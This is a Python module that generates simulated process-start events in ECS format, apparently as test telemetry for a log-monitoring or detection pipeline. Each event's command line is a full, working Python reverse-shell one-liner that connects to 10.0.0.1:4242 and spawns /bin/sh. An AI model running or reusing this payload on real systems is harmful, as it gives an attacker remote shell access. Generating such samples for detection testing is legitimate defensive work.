# log_collector/process_activity.py
from log_parser.ecs_mapper import create_ecs_event
import datetime
import secrets


def collect_process_activity(num_events=10):
    """
    Simulates the collection of process activity events.
    In a real implementation, this function would use a library like psutil
    to get real process information.
    Args:
        num_events (int): The number of simulated events to generate.
    Returns:
        list: A list of dictionaries, where each dictionary represents a
              parsed process activity event.
    """
    events = []
    for _ in range(num_events):
        pid = secrets.randbelow(19001) + 1000
        ppid = secrets.randbelow(901) + 100
        command_line = (
            "/usr/bin/python3 -c 'import socket,os,pty;s=socket.socket("
            "socket.AF_INET,socket.SOCK_STREAM);"
            "s.connect((\"10.0.0.1\",4242));os.dup2(s.fileno(),0);"
            "os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            "pty.spawn(\"/bin/sh\")'"
        )

        data = {
            "message": f"Process {pid} started.",
            "timestamp": datetime.datetime.now(
                datetime.timezone.utc).isoformat(),
            "event_action": "process_started",
            "process_pid": pid,
            "process_parent_pid": ppid,
            "process_command_line": command_line,
        }
        ecs_event = create_ecs_event(
            data, event_category="process",
            event_provider="process_activity")
        events.append(ecs_event)

    return events
